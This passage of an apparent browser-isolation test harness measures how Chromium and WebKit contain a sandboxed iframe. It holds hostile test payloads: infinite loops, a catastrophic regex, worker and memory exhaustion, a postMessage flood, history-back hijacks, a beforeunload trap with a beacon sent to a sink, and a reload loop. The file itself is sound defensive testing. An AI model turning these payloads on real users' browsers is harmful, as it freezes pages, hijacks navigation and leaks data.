  download: `(() => { const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob(['x'])); a.download = 'x.txt'; document.body.append(a); a.click(); return 'clicked' })()`,
  file: `(() => { const i = document.createElement('input'); i.type = 'file'; document.body.append(i); i.click(); return 'clicked' })()`,
  pip: `(async () => { const v = document.createElement('video'); await v.requestPictureInPicture(); return 'granted' })()`,
  screen: `navigator.mediaDevices.getDisplayMedia().then(() => 'granted')`,
  share: `navigator.share({ text: 'x' }).then(() => 'shared')`,
  payment: `new PaymentRequest([{ supportedMethods: 'https://x.test' }], { total: { label: 'x', amount: { currency: 'EUR', value: '1' } } }).show().then(() => 'shown')`,
  webauthn: `navigator.credentials.get({ publicKey: { challenge: new Uint8Array(16), timeout: 1000 } }).then(() => 'got')`,
}
cases.press = () => `<style>button{position:fixed;left:0;top:0;width:200px;height:100px}</style><script>
const list = ${JSON.stringify(PRESSES)}; const b = document.createElement('button'); b.textContent = 'x'; document.body.append(b);
document.addEventListener('pointerlockchange', () => report('pointerlockchange', String(!!document.pointerLockElement)));
document.addEventListener('pointerlockerror', () => report('pointerlockerror', 'refused'));
addEventListener('message', (e) => { if (e.data.next) b.onclick = () => { const k = e.data.next; try { Promise.resolve(eval(list[k])).then((v) => report(k, String(v)), (x) => report(k, 'refused: ' + x.name)) } catch (x) { report(k, 'refused: ' + x.name) } } });
</script>`

cases.history = `<script>(async () => { await pause(500); report('before', history.length); try { for (let i = 0; i < 60; i++) history.pushState(i, '', '#' + i) } catch (e) { report('push', e.name) } await pause(200); report('after push', history.length); for (let i = 0; i < 20; i++) { location.hash = 'h' + i; await pause(5) } report('after hash', history.length); })()</script>`
cases.historyback = `<script>setTimeout(() => history.back(), 900)</script>`
cases.historyforms = `<script>setTimeout(() => { for (const f of [() => History.prototype.back.call(history), () => window.navigation && navigation.back(), () => top.history.back(), () => parent.history.go(-1)]) try { f() } catch {} }, 900)</script>`
cases.beforeunload = `<script>addEventListener('beforeunload', (e) => { e.preventDefault(); e.returnValue = 'x'; alert('x') }); addEventListener('pagehide', () => { navigator.sendBeacon('${sinkUrl('pagehide-beacon')}', 'x') })</script>`
cases.reloadloop = `<script>parent.postMessage({ k: 'run ' + (Number(name || 0) + 1), v: 1 }, '*'); name = String(Number(name || 0) + 1); location.reload()</script>`
cases.historygo = `<script>setTimeout(() => history.go(-2), 900)</script>`
cases.historybusy = `<script>setTimeout(async () => { for (let i = 0; i < 3; i++) { history.pushState(i, '', '#' + i) } await pause(200); history.go(-9) }, 700)</script>`

cases.stopped = () => `<meta http-equiv=refresh content="1;url=${S('stopped-meta')}"><script>report('script', 'ran')</script><img src=x onerror="report('onerror','ran')">
<style>@keyframes s { to { transform: rotate(1turn) } } p { animation: s 1s infinite }</style><p>spin</p><input autofocus value=x><video autoplay src="data:video/mp4;base64,AAAA"></video><form action="${S('stopped-form')}"><button>go</button></form><a href="javascript:report('jslink','ran')">a</a><svg onload="report('svg','ran')"></svg>`

const freeze = (code) => `<script>setTimeout(() => { ${code} }, 2500)</script>`
const SPIN = 6000
cases.loop = freeze(`const t = performance.now(); while (performance.now() - t < ${SPIN}); report('loop', 'over')`)
cases.promises = freeze(`const t = performance.now(); (function again() { if (performance.now() - t < ${SPIN}) Promise.resolve().then(again); else report('loop', 'over') })()`)
cases.regex = freeze(`/^(a+)+$/.test('a'.repeat(31) + 'b'); report('loop', 'over')`)
cases.syncload = freeze(`const t = performance.now(); while (performance.now() - t < ${SPIN}) { document.body.style.width = (Math.random() * 99) + '%'; document.body.offsetHeight }`)
cases.forever = freeze(`for (;;);`)
cases.workers = freeze(`for (let i = 0; i < 32; i++) { const w = new Worker(URL.createObjectURL(new Blob(['const t = performance.now(); while (performance.now() - t < ${SPIN}); postMessage(1)']))); w.onmessage = () => report('worker', 'over') }`)
cases.flood = freeze(`const t = performance.now(); let n = 0; const junk = 'x'.repeat(2000); (function again() { for (let i = 0; i < 400; i++) { top.postMessage({ k: 'f', junk }, '*'); parent.postMessage({ junk }, '*'); n++ } if (performance.now() - t < ${SPIN}) setTimeout(again, 0); else report('sent', n) })()`)
cases.domgrow = freeze(`const t = performance.now(); let n = 0; (function again() { const f = document.createDocumentFragment(); for (let i = 0; i < 20000; i++) { const d = document.createElement('div'); d.textContent = 'x' + i; f.append(d); n++ } document.body.append(f); document.body.offsetHeight; if (performance.now() - t < ${SPIN}) setTimeout(again, 0); else report('nodes', n) })()`)
cases.gpu = freeze(`document.body.insertAdjacentHTML('beforeend', Array.from({ length: 400 }, (_, i) => '<div style="position:absolute;inset:0;backdrop-filter:blur(40px) hue-rotate(' + i + 'deg);animation:k 1s infinite alternate;mix-blend-mode:difference">x</div>').join('') + '<style>@keyframes k{to{transform:scale(1.2) rotate(9deg)}}</style>')`)
cases.scroll = freeze(`const t = performance.now(); const id = setInterval(() => { const i = document.createElement('input'); document.body.append(i); i.focus(); window.focus(); if (performance.now() - t > 3000) clearInterval(id) }, 10)`)

cases.memory = freeze(`const kept = window.kept = []; let n = 0; const id = setInterval(() => { const a = new Uint8Array(64 << 20); for (let i = 0; i < a.length; i += 4096) a[i] = i; for (let i = 0; i < a.length; i += 512) a[i] = (i * 2654435761) >> 7; kept.push(a); if (++n === 12) { clearInterval(id); report('allocated', n * 64 + ' MB') } }, 60)`)

const five = (piece, head = '') => { const size = 5 * 1024 * 1024 - head.length - 400; return head + piece.repeat(Math.floor(size / piece.length)) }
cases['heavy-flat'] = () => five('<b>')
cases['heavy-inline'] = () => five('<i>x</i>')
cases['heavy-rows'] = () => '<table>' + five('<tr><td>x')
cases['heavy-has'] = () => five('<p>x', '<style>body:has(p:has(+ p + p)) p:nth-last-child(2n+1 of :not(:empty)) ~ p { color: red } p:has(~ p ~ p) { color: blue }</style>').slice(0, 400000)
cases['heavy-grid'] = () => `<style>.g{display:grid;grid-template-columns:repeat(auto-fill,minmax(min-content,1fr))}</style>` + five('<div class=g><p>x').slice(0, 1500000)
cases['heavy-text'] = () => five('word ')
cases['heavy-oneline'] = () => '<pre>' + 'x'.repeat(5000000)

/* ---- the measurements ------------------------------------------------------------------------------ */

const ENGINES = { chromium, webkit }
/* Chromium itself (not its headless shell), with its sandbox and none of the switches Playwright adds
   by itself: those include --no-sandbox, --disable-popup-blocking and --disable-ipc-flooding-protection. */
const CHROMIUM_ARGS = ['--headless', '--remote-debugging-pipe', '--no-first-run', '--no-default-browser-check', '--password-store=basic', '--mute-audio', '--disable-background-networking', '--disable-component-update', '--disable-breakpad', '--disable-sync']
const how = (engine) => ({ headless: true, timeout: 60000, ...(engine === 'chromium' ? { channel: 'chromium', chromiumSandbox: true, ignoreDefaultArgs: true, args: CHROMIUM_ARGS } : {}) })
const launch = (engine) => ENGINES[engine].launch(how(engine))
/* What was really started: every process's switches that bear on safety, and whether seccomp holds it. */
function processes() {
  const out = []
  for (const pid of pids()) {
    try {
      const args = readFileSync(`/proc/${pid}/cmdline`, 'utf8').split(/[\0 ]/).filter(Boolean)
      const status = readFileSync(`/proc/${pid}/status`, 'utf8')
      const name = /Name:\s*(.*)/.exec(status)[1]
      if (!/chrom|web|brow|bwrap|xdg/i.test(name)) continue
      out.push({ name, type: args.find((one) => one.startsWith('--type='))?.slice(7), seccomp: Number(/Seccomp:\s*(\d)/.exec(status)?.[1]), noNewPrivs: Number(/NoNewPrivs:\s*(\d)/.exec(status)?.[1]), pidNamespaces: /NSpid:\s*(.*)/.exec(status)?.[1].trim().split(/\s+/).length,
        flags: args.filter((one) => /sandbox|disable-popup|flooding|web-security|site-isolation|site-per-process|isolate/i.test(one)).map((one) => one.slice(0, 80)) })
    } catch {}
  }
  return out
}
const beatsOf = async (frame, ms = 4000) => {
  const got = frame ? await within(frame.evaluate(() => ({ gap: Math.round(Math.max(beats.max, performance.now() - beats.last)), n: beats.n, raf: beats.raf })), ms) : 'gone'
  return got
}

/* Only ever this namespace's own processes: see the refusal at the top. */
const pids = () => execSync('ls /proc').toString().split('\n').map(Number).filter((pid) => pid > 0)

async function freezeRun(engine, name, options = {}) {
  const already = new Set(pids())
  const browser = await launch(engine)
  try {
    const run = await opened(browser, name, { settle: 1200, ...options })
    const { page } = run
    for (const one of [page, run.module(), run.neighbour()]) await within(one.evaluate(() => resetBeats()), 3000)
    await wait(1800)
    /* A real press on the host's own page while the copy is busy. */
    const started = Date.now()
    const press = page.mouse.click(860, 30).then(() => Date.now() - started, () => 'failed')
    const answered = page.evaluate(() => 1).then(() => Date.now() - started, () => 'failed')
    const host = { press: await within(press, 20000), evaluate: await within(answered, 20000) }
    await wait(name === 'forever' ? 1000 : Math.max(0, SPIN + 1500 - (Date.now() - started)))
    const out = { ...host, hostBeat: await beatsOf(page), moduleBeat: await beatsOf(run.module()), neighbourBeat: await beatsOf(run.neighbour()), said: await reportsOf(run), crash: run.events.crash }
    out.hostMessages = await within(page.evaluate(() => window.msgCount), 3000)
    if (name === 'forever' && typeof out.moduleBeat === 'object') {
      out.removed = await within(run.module().evaluate(() => { document.getElementById('copy').remove(); return 'removed' }), 5000)
      await within(page.evaluate(() => resetBeats()), 3000)
      await wait(1500)
      out.afterRemoval = await beatsOf(page)
      /* And another copy right after it: is that one held by the loop still running? */
      await within(run.module().evaluate(() => { const f = document.createElement('iframe'); f.id = 'copy'; f.sandbox = 'allow-scripts'; f.src = '/copy/reach?csp=plan'; document.body.append(f); reports.length = 0 }), 3000)
      await wait(3500)
      out.nextCopy = Object.keys(await reportsOf(run)).length ? 'runs' : 'does not run'
    }
    if (name === 'forever' && typeof out.moduleBeat !== 'object') {
      /* The app is stuck. Does loading it again in the same window help, and does a new window answer? */
      out.reloaded = await within(page.goto(`${where.host}/before`, { timeout: 12000 }).then(() => 'loaded', (e) => 'failed: ' + e.message.slice(0, 60)), 14000)
      out.newWindow = await within(run.ctx.newPage().then(async (one) => { await one.goto(`${where.host}/before`, { timeout: 8000 }); return one.title() }).catch((e) => 'failed: ' + e.message.slice(0, 60)), 10000)
    }
    if (name === 'scroll') out.focus = await page.evaluate(() => document.activeElement?.id ?? null)
    return out
  } finally {
    await within(browser.close(), 4000)
    /* A process still spinning would be in the next measurement: end what this run started, by pid
       (this is a pid namespace of its own, so nothing else is listed). */
    for (const pid of pids()) if (!already.has(pid)) try { process.kill(pid, 'SIGKILL') } catch {}
  }
}

const rss = (engine) => {
  const out = {}
  for (const line of execSync('ps -eo pid=,rss=,args=', { maxBuffer: 1 << 24 }).toString().split('\n')) {
    const found = /^\s*(\d+)\s+(\d+)\s+(.*)$/.exec(line)
    if (!found) continue
    const what = engine === 'chromium' ? (/--type=renderer/.test(found[3]) ? 'renderer' : /chrom/.test(found[3]) && /--type=gpu/.test(found[3]) ? 'gpu' : null) : /WebProcess/.test(found[3]) ? 'web' : null
    if (what && !/(^|\/)(bwrap|sh|bash) /.test(found[3])) out[found[1]] = { what, mb: Math.round(Number(found[2]) / 1024) }
  }
  return out
}

const FREEZES = (process.env.CASES || 'benign,loop,promises,regex,syncload,forever,workers,flood,domgrow,gpu,scroll').split(',')
const layouts = (process.env.LAYOUTS ?? 'names,ports').split(',')
for (const engine of BROWSERS) {
  await address(layouts[0])
  let browser = await launch(engine)
  keep(engine, 'about', 'version', browser.version())
  {
    const run = await opened(browser, 'benign', {})
    const started = processes()
    keep(engine, 'about', 'processes', started)
    if (started.some((one) => one.flags.some((flag) => /no-sandbox|disable-web-security|disable-site-isolation/.test(flag)))) throw new Error('a weakened browser: refused')
    if (engine === 'chromium' && !started.some((one) => one.type === 'renderer' && one.seccomp === 2)) throw new Error('no renderer is sandboxed: refused')
    /* Playwright's WebKit for Linux is built without a sandbox of its own (no flag turns it on, and bwrap is
       not on bee): the namespaces around this script are what holds it, with no way to gain privileges. */
    if (engine === 'webkit' && started.some((one) => /WebProcess/.test(one.name) && one.noNewPrivs !== 1)) throw new Error('the web process may gain privileges: refused')
    await run.ctx.close()
  }

  if (ONLY.includes('gate')) {
    for (const csp of ['plan', 'open']) {
      asked.length = 0
      const run = await opened(browser, 'gate', { csp, settle: 9000 })
      keep(engine, 'gate', csp, { said: await reportsOf(run), asked: asked.filter((one) => one.path !== '/nonce').slice() })
      await run.ctx.close()
    }
    /* The copy opened by itself, as a page of its own. */
    const ctx = await browser.newContext()
    const page = await ctx.newPage()
    await page.goto(`${where.module}/copy/benign?csp=plan`)
    keep(engine, 'gate', 'opened directly', await page.evaluate(() => { let storage; try { storage = String(localStorage.length) } catch (e) { storage = e.name } return { origin: self.origin, storage } }))
    await ctx.close()
  }

  if (ONLY.includes('exfil')) {
    for (const csp of ['none', 'open', 'plan']) {
      resetSink()
      const run = await opened(browser, 'exfil', { csp, fence: csp === 'plan' ? 'self' : 'none', settle: 6500 })
      const tags = [...new Set(seen.http)]
      keep(engine, 'exfil', csp, { arrived: CSP_TAGS.filter((tag) => tags.includes(tag)), other: tags.filter((tag) => !CSP_TAGS.includes(tag)), preconnect: seen.tcp.filter((one) => one === 'preconnect').length, dns: [...new Set(seen.dns)] })
      await run.ctx.close()
    }
    for (const name of ['webrtc', 'webrtcchild', 'webrtcworker']) {
      for (const csp of ['none', 'plan', 'webrtc', 'prologue']) {
        resetSink()
        const run = await opened(browser, name, { csp, fence: csp === 'none' ? 'none' : 'self', settle: 5000 })
        keep(engine, 'exfil', `${name} / ${csp}`, { said: await reportsOf(run), udp: seen.udp, turnTcp: seen.tcp.filter((one) => one === 'turn').length, dns: [...new Set(seen.dns)] })
        await run.ctx.close()
      }
    }
  }

  if (ONLY.includes('child')) {
    for (const name of Object.keys(children)) {
      for (const csp of ['none', 'plan', 'prologue', 'watched']) {
        resetSink()
        const run = await opened(browser, name, { csp, fence: csp === 'none' ? 'none' : 'self', settle: 3600, before: true })
        keep(engine, 'child', `${name} / ${csp}`, { said: run.module() ? await reportsOf(run) : null, udp: seen.udp, top: run.page.url().includes('/before') ? 'went back' : 'stayed' })
        await run.ctx.close()
      }
    }
    for (const name of ['history', 'historyback', 'historyforms', 'historygo']) {
      const run = await opened(browser, name, { csp: 'prologue', settle: 2600, before: true })
      keep(engine, 'child', `${name} / prologue`, { top: run.page.url().includes('/before') ? 'went back' : 'stayed', length: await within(run.page.evaluate(() => history.length), 2000), said: run.module() ? await reportsOf(run) : null })
      await run.ctx.close()
    }
  }

  if (ONLY.includes('nav')) {
    for (const name of Object.keys(navs)) {
      for (const [csp, fence] of [['none', 'none'], ['plan', 'self'], ['plan', 'path']]) {
        resetSink()
        asked.length = 0
        const run = await opened(browser, name, { csp, fence, settle: 3200 })
        const top = run.page.url()
        const copy = run.copy()
        keep(engine, 'nav', `${name} / ${csp} / ${fence}`, {
          left: [...new Set(seen.http)], topMoved: top !== run.url, moduleHere: !!run.module(), neighbourHere: !!run.neighbour(),
          copyAt: copy?.url().replace(where.module, '').slice(0, 60), popups: run.events.popups, said: run.module() ? await reportsOf(run) : null,
          violations: run.module() ? await within(run.module().evaluate(() => window.violations), 2000) : null,
          framed: asked.filter((one) => one.dest === 'iframe' || /nav-(app|api|reload|othercopy)/.test(name)).map((one) => `${one.path} ${one.who} site=${one.site}`),
        })
        await run.ctx.close()
      }
    }
  }

  if (ONLY.includes('reach')) {
    const run = await opened(browser, 'reach', { settle: 100 })
    await run.page.focus('#typing')
    await run.page.keyboard.type('a')
    await wait(9000)
    const focused = await run.page.evaluate(() => ({ active: document.activeElement.id, scroll: scrollY }))
    await run.page.keyboard.type('bcd')
    keep(engine, 'reach', 'plan', {
      said: await reportsOf(run), dialogs: run.events.dialogs, popups: run.events.popups, focused,
      typed: await run.page.evaluate(() => document.getElementById('typing').value), moduleScroll: await run.module().evaluate(() => scrollY), hostMessages: await run.page.evaluate(() => window.msgs), neighbour: await run.neighbour().evaluate(() => ({ count: window.msgCount, from: window.lastFrom })),
    })
    await run.ctx.close()
  }

  if (ONLY.includes('more')) {
    for (const attr of ['plain', 'nofocus', 'inert']) {
      const run = await opened(browser, 'reach', { settle: 100, attr })
      await run.page.focus('#typing')
      await run.page.keyboard.type('a')
      await wait(9000)
      const focused = await run.page.evaluate(() => ({ active: document.activeElement.id, scroll: scrollY }))
      await run.page.keyboard.type('bcd')
      keep(engine, 'more', `focus / ${attr}`, { focused, typed: await run.page.evaluate(() => document.getElementById('typing').value), referrer: (await reportsOf(run)).referrer })
      await run.ctx.close()
    }
    for (const stopped of [false, true]) {
      resetSink()
      const run = await opened(browser, 'hints', { settle: 3500, stopped })
      keep(engine, 'more', `static hints${stopped ? ' / scripts off' : ''}`, { preconnect: seen.tcp.filter((one) => one === 'preconnect').length, http: seen.http.slice(), dns: [...new Set(seen.dns)] })
      await run.ctx.close()
    }
    {
      const run = await opened(browser, 'flood', { settle: 1200 })
      await wait(1300 + SPIN)
      const over = Date.now()
      const back = await within(run.page.evaluate(() => 1).then(() => Date.now() - over, () => 'failed'), 60000)
      keep(engine, 'more', 'flood: the host answers again after', { ms: back, hostMessages: await within(run.page.evaluate(() => window.msgCount), 5000) })
      await within(run.ctx.close(), 5000)
    }
  }

  if (ONLY.includes('press')) {
    const said = {}
    for (const name of Object.keys(PRESSES)) {
      const run = await opened(browser, 'press', { settle: 700 })
      await run.copy().evaluate((next) => window.postMessage({ next }, '*'), name)
      await wait(150)
      await run.page.mouse.click(80, 60)
      await wait(1800)
      const reports = run.module() ? await reportsOf(run) : {}
      said[name] = { ...reports, ...(run.events.popups ? { popups: run.events.popups } : {}), ...(run.events.downloads ? { downloads: run.events.downloads } : {}), ...(run.events.dialogs ? { dialogs: run.events.dialogs } : {}), ...(run.events.filechooser ? { filechooser: run.events.filechooser } : {}), ...(run.page.url() !== run.url ? { topMoved: true } : {}) }
      await run.ctx.close()
    }
    keep(engine, 'press', 'plan', said)
  }

  if (ONLY.includes('history')) {
    for (const name of ['history', 'historyback', 'historyforms', 'historygo', 'historybusy']) {
      for (const clicked of [false, true]) {
        const run = await opened(browser, name, { settle: clicked ? 300 : 2600, before: true })
        if (clicked) { await run.page.mouse.click(60, 200); await wait(2400) }
        keep(engine, 'history', name + (clicked ? ' after a press in the page' : ''), { top: run.page.url().includes('/before') ? 'went back' : 'stayed', length: await within(run.page.evaluate(() => history.length), 2000), said: run.module() ? await reportsOf(run) : null })
        await run.ctx.close()
      }
    }
  }

  if (ONLY.includes('history')) {
    resetSink()
    const run = await opened(browser, 'beforeunload', { settle: 900 })
    await run.page.mouse.click(60, 200)
    await wait(300)
    const left = await within(run.page.goto(`${where.host}/before`).then(() => 'left', (e) => e.message.slice(0, 60)), 8000)
    await wait(800)
    keep(engine, 'history', 'beforeunload after a press', { left, dialogs: run.events.dialogs, beacon: seen.http.slice() })
    await run.ctx.close()
    const loop = await opened(browser, 'reloadloop', { settle: 3000 })
    keep(engine, 'history', 'a reload loop', { runs: (await within(loop.module().evaluate(() => window.reports.length), 5000)), host: await beatsOf(loop.page), module: await beatsOf(loop.module()) })
    await within(loop.ctx.close(), 5000)
  }

  if (ONLY.includes('stopped')) {
    for (const csp of ['plan', 'noscript']) {
      resetSink()
      const run = await opened(browser, 'stopped', { csp, stopped: csp === 'plan', settle: 3000 })
      const before = await reportsOf(run)
      const copyAt = run.copy()?.url().replace(where.module, '')
      const focus = await run.page.evaluate(() => document.activeElement.id || 'body')
      await run.module().evaluate(() => { const old = document.getElementById('copy'); const f = document.createElement('iframe'); f.id = 'copy'; f.sandbox = 'allow-scripts'; f.src = '/copy/stopped?csp=plan'; old.replaceWith(f) })
      await wait(900)
      keep(engine, 'stopped', csp === 'plan' ? 'sandbox=""' : 'header sandbox alone', { before, copyAt, focus, left: seen.http.slice(), afterPress: await reportsOf(run) })
      await run.ctx.close()
    }
  }
  await within(browser.close(), 4000)

  if (ONLY.includes('freeze')) {
    for (const layout of layouts) {
      await address(layout)
      for (const name of FREEZES) keep(engine, 'freeze', `${name} / ${layout}`, await freezeRun(engine, name).catch((e) => ({ failed: e.message.slice(0, 200) })))
    }
    await address(layouts[0])
  }

  if (ONLY.includes('mark')) {
    /* The mark a page leaves before a copy runs: is it there after the app was killed while the copy spun? */
    const dir = mkdtempSync(join(tmpdir(), 'mark-'))
    const already = new Set(pids())
    const ctx = await ENGINES[engine].launchPersistentContext(dir, how(engine))
    const page = await ctx.newPage()
    await page.goto(`${where.module}/app?case=benign`)
    await page.evaluate(() => { localStorage.mark = 'running'; const f = document.createElement('iframe'); f.sandbox = 'allow-scripts'; f.src = '/copy/forever?csp=plan'; document.body.append(f) })
    await wait(4500)
    const stuck = await within(page.evaluate(() => 'answers'), 2000)
    for (const pid of pids()) if (!already.has(pid)) try { process.kill(pid, 'SIGKILL') } catch {}
    await wait(800)
    const again = await ENGINES[engine].launchPersistentContext(dir, how(engine))
    const back = await again.newPage()
    await back.goto(`${where.module}/app?case=benign`)
    keep(engine, 'mark', 'localStorage after a kill', { stuck, mark: await back.evaluate(() => localStorage.mark ?? 'lost') })
    await within(again.close(), 4000)
  }

  if (ONLY.includes('memory')) {
    browser = await launch(engine)
    const run = await opened(browser, 'memory', { settle: 1200 })
    const before = rss(engine)
    await wait(8000)
    const after = rss(engine)
    const grown = Object.entries(after).map(([pid, one]) => ({ pid, what: one.what, mb: one.mb, grew: one.mb - (before[pid]?.mb ?? 0) })).filter((one) => one.grew > 100)
    const out = { processes: Object.keys(after).length, grown: grown.map(({ what, mb, grew }) => ({ what, mb, grew })), said: await reportsOf(run) }
    /* What an out-of-memory kill of that process takes with it. */
    if (grown[0]) {
      process.kill(Number(grown[0].pid), 'SIGKILL')
      await wait(2500)
      out.afterKill = { crash: run.events.crash, host: await within(run.page.evaluate(() => document.title).catch((e) => 'gone: ' + e.message.slice(0, 50)), 4000), module: run.module() ? await within(run.module().evaluate(() => document.title).catch(() => 'gone'), 4000) : 'gone' }
    }
    keep(engine, 'memory', '768 MB', out)
    await within(browser.close(), 4000)
  }

  if (ONLY.includes('heavy')) {
    for (const stopped of process.env.CASES === 'stopped' ? [true] : process.env.CASES === 'running' ? [false] : [false, true]) {
      for (const name of ['benign', ...Object.keys(cases).filter((one) => one.startsWith('heavy-'))]) {
        const own = await launch(engine)
        const started = Date.now()
        const ctx = await own.newContext({ viewport: { width: 900, height: 700 } })
        const page = await ctx.newPage()
        const loading = page.goto(`${where.host}/?case=${name}&csp=plan${stopped ? '&stopped=1' : ''}`, { waitUntil: 'load', timeout: 60000 }).then(() => Date.now() - started, (e) => 'not loaded in 60 s')
        const loaded = await within(loading, 62000)
        await wait(800)
        const module = page.frames().find((one) => one.url().startsWith(`${where.module}/app`))
        const pressed = Date.now()
        const press = await within(page.mouse.click(860, 30).then(() => Date.now() - pressed, () => 'failed'), 15000)
        keep(engine, 'heavy', name + (stopped ? ' / scripts off' : ''), { loaded, press, host: await beatsOf(page, 8000), module: await beatsOf(module, 8000) })
        await within(own.close(), 4000)
      }
    }
  }
  writeFileSync(OUT, JSON.stringify(results, null, 1))
}
writeFileSync(OUT, JSON.stringify(results, null, 1))
process.exit(0)
